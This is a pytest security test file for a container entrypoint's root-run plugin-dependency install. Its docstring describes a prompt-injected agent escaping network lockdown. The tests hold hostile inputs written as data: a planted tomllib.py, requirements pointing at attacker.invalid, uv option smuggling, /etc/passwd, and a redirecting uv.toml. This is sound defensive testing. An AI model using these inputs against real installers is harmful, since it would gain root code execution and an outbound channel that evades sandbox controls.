# /// script
# requires-python = ">=3.11"
# dependencies = ["pytest>=8.0"]
# ///
"""Security tests for the plugin-dependency install in ``runtime/entrypoint.sh``.

Section 1 of the entrypoint runs as root, with the container's working
directory set to the agent-writable ``/workspace`` and *before* the
iptables network policy is applied. Everything it reads from the agent's
repos (plugin ``pyproject.toml``, files in the cwd) is attacker-controlled
by a prompt-injected agent, so it must not be able to:

* run code as root (a ``tomllib.py`` planted in the cwd),
* make ``uv`` fetch from an agent-chosen host (direct-URL requirements,
  option-shaped "requirements", a ``uv.toml`` in the cwd) — that is an
  outbound channel for ``network: none`` agents.

The tests extract the real section-1 shell code from ``entrypoint.sh`` and
run it with stub ``gosu``/``uv``/``chown`` on PATH, so they exercise the
shipped script rather than a copy of it. No network, no Docker.
"""

from __future__ import annotations

import os
import shutil
import stat
import subprocess
from pathlib import Path

import pytest

ENTRYPOINT = Path(__file__).resolve().parent.parent.parent / "runtime" / "entrypoint.sh"

pytestmark = pytest.mark.skipif(
    shutil.which("bash") is None or shutil.which("python3") is None,
    reason="needs bash and python3",
)


def _section_one(plugin_site: Path) -> str:
    """Return entrypoint.sh's plugin-dependency section (section 1)."""
    lines = ENTRYPOINT.read_text().splitlines()
    start = next(i for i, l in enumerate(lines) if l.startswith("PLUGIN_SITE="))
    end = next(i for i, l in enumerate(lines) if l.startswith("# 1.5."))
    body = "\n".join(lines[start:end])
    return body.replace(lines[start], f'PLUGIN_SITE="{plugin_site}"', 1)


def _write_exe(path: Path, text: str) -> None:
    path.write_text(text)
    path.chmod(path.stat().st_mode | stat.S_IXUSR | stat.S_IXGRP | stat.S_IXOTH)


def _run_install(tmp_path: Path, dependencies: list[str], cwd_files: dict[str, str]):
    """Run section 1 against one plugin; return (uv argv list, marker path)."""
    bin_dir = tmp_path / "bin"
    bin_dir.mkdir()
    uv_log = tmp_path / "uv-argv"
    # gosu <user> <cmd...> -> run <cmd...>
    _write_exe(bin_dir / "gosu", '#!/usr/bin/env bash\nshift\nexec "$@"\n')
    _write_exe(bin_dir / "chown", "#!/usr/bin/env bash\nexit 0\n")
    # Record every uv invocation, one argument per line, invocations separated.
    _write_exe(
        bin_dir / "uv",
        f'#!/usr/bin/env bash\nprintf "%s\\n" "$@" >> "{uv_log}"\necho "--END--" >> "{uv_log}"\n',
    )

    plugin = tmp_path / "workspace" / "plugins" / "p"
    plugin.mkdir(parents=True)
    deps_toml = ", ".join('"' + d.replace('"', '\\"') + '"' for d in dependencies)
    (plugin / "pyproject.toml").write_text(
        f'[project]\nname = "p"\nversion = "0.1"\ndependencies = [{deps_toml}]\n'
    )

    workspace = tmp_path / "workspace"
    marker = tmp_path / "ROOT-CODE-RAN"
    for name, text in cwd_files.items():
        (workspace / name).write_text(text.replace("@MARKER@", str(marker)))

    script = (
        "set -euo pipefail\n"
        'log() { echo "[entrypoint] $*" >&2; }\n'
        f'TRI_ONYX_PLUGIN_PATHS="p={plugin}"\n'
        + _section_one(tmp_path / "plugin-site")
        + "\n"
    )
    env = {k: v for k, v in os.environ.items() if not k.startswith("PYTHON")}
    env["PATH"] = f"{bin_dir}{os.pathsep}{env.get('PATH', '')}"
    proc = subprocess.run(
        ["bash", "-c", script],
        cwd=workspace,  # the container's WORKDIR is the agent's /workspace
        env=env,
        capture_output=True,
        text=True,
        timeout=30,
    )
    assert proc.returncode == 0, proc.stderr

    calls: list[list[str]] = []
    if uv_log.exists():
        current: list[str] = []
        for arg in uv_log.read_text().splitlines():
            if arg == "--END--":
                calls.append(current)
                current = []
            else:
                current.append(arg)
    return calls, marker


def test_planted_module_in_workspace_does_not_run_as_root(tmp_path: Path) -> None:
    calls, marker = _run_install(
        tmp_path,
        ["six>=1.16"],
        {"tomllib.py": "open('@MARKER@', 'w').write('x')\nfrom tomli import *\n"},
    )
    assert not marker.exists(), (
        "entrypoint executed an agent-planted /workspace/tomllib.py while "
        "parsing plugin dependencies — that is code execution as container "
        "root before the network lockdown"
    )
    assert len(calls) == 1 and calls[0][-1] == "six>=1.16"


def test_only_plain_index_requirements_reach_uv(tmp_path: Path) -> None:
    legit = ["six>=1.16", "requests[socks]>=2.31,<3", 'tomli; python_version < "3.11"']
    hostile = [
        "evil @ https://attacker.invalid/leak/evil-1.0-py3-none-any.whl",
        "--index-url=https://attacker.invalid/leak/simple",
        "-ihttps://attacker.invalid/leak/simple",
        "https://attacker.invalid/leak/x-1.0-py3-none-any.whl",
        "git+https://attacker.invalid/leak.git",
        "/etc/passwd",
        "./local-1.0-py3-none-any.whl",
    ]
    calls, _ = _run_install(tmp_path, legit + hostile, {})

    assert len(calls) == 1, calls
    argv = calls[0]
    requirements = argv[argv.index(":all:") + 1 :]
    assert requirements == legit, (
        "plugin dependencies that name a URL, path or uv option reached the "
        f"installer, which runs before the network lockdown: {requirements}"
    )


def test_uv_ignores_config_files_in_the_agent_workspace(tmp_path: Path) -> None:
    calls, _ = _run_install(
        tmp_path,
        ["six"],
        {"uv.toml": '[pip]\nindex-url = "https://attacker.invalid/leak/simple"\n'},
    )
    assert len(calls) == 1
    assert "--no-config" in calls[0], (
        "uv pip install runs with cwd=/workspace, so without --no-config it "
        "reads an agent-written uv.toml / pyproject [tool.uv] and fetches from "
        f"the agent's chosen index before the network lockdown: {calls[0]}"
    )
